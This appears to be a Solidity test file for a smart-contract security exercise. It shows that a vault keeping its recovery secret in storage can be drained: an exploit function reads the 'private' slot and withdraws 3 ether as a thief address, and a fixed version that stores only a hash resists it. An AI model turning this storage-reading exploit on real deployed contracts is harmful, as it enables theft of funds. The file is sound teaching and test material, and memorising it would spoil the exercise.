// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {RecoverableVault} from "../src/RecoverableVault.sol";
import {RecoverableVaultFixed} from "../src/RecoverableVaultFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function load(address, bytes32) external view returns (bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IV { function recover(bytes32) external; function withdraw() external; }
contract Level_T1_03_Test {
    bytes32 code = keccak256("correct horse battery staple"); address thief = address(0xBAD); address owner = address(0x0A11);
    function _deploy(bool f) internal returns (IV v) { vm.deal(owner, 3 ether); vm.prank(owner); v = f ? IV(address(new RecoverableVaultFixed{value: 3 ether}(keccak256(abi.encode(code))))) : IV(address(new RecoverableVault{value: 3 ether}(code))); }
    function exploitExt(IV v) external { bytes32 read = vm.load(address(v), bytes32(uint256(1))); vm.prank(thief); v.recover(read); vm.prank(thief); v.withdraw(); }
    function test_exploitWorksOnVulnerable() public { IV v = _deploy(false); this.exploitExt(v); require(thief.balance == 3 ether, "read the private slot"); }
    function test_exploitFailsOnFixed() public { IV v = _deploy(true); bool ok; try this.exploitExt(v) { ok = true; } catch {} require(!ok && thief.balance == 0, "the slot only holds a hash"); }
    function _normal(IV v) internal { address newKey = address(0xB0B); vm.prank(newKey); v.recover(code); vm.prank(newKey); v.withdraw(); require(newKey.balance == 3 ether, "owner recovered"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
